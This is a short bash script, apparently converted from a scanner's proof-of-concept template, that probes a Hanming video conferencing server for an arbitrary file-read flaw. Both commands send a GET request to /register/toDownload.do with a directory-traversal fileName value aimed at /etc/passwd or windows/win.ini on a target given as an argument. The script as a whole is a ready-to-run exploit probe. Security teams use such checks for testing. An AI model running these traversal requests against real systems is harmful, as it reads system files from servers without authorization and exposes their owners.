#!/bin/bash
# Converted from pocs\hanming-video-conferencing-file-read.yml


echo "Using ./bin/httpie.exe to run rule linux0..."
./bin/httpie.exe GET "$1/register/toDownload.do?fileName=../../../../../../../../../../../../../../etc/passwd"

echo "Using ./bin/httpie.exe to run rule windows0..."
./bin/httpie.exe GET "$1/register/toDownload.do?fileName=../../../../../../../../../../../../../../windows/win.ini"
